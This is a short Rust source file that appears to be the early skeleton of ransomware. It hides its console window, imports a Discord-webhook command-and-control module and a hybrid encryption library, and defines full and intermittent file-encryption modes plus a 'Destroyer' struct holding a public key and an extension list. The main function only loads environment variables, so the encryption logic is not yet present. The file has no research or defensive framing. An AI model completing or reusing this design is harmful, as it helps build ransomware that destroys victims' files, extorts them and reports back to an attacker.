#![windows_subsystem = "windows"] // Uncomment to link as a GUI-subsystem PE (no console window) 

mod pkg;
mod c2;
use c2::discord::DiscordWebhook;
use std::{path::PathBuf};
use fluxencrypt::{Config, HybridCipher, env};
use fluxencrypt::keys::{KeyPair, private_key, public_key};


#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum EncryptionMode {
    Full, // Encrypt the entire file.
    PartialSmallChunks, // Partial (intermittent) encryption using small chunks.
    PartialLargeChunks, // Partial (intermittent) encryption using large chunks.
}

struct Destroyer {
    public_key : String,
    black_list_extensions : Vec<String>,
}

impl Destroyer {
    fn new(public_key: String) -> Result<Destroyer , String> {
        Ok(Destroyer { 
            public_key,
            black_list_extensions: pkg::black_list(),
        })
    }
}


fn main() {
    dotenvy::dotenv().ok();
}
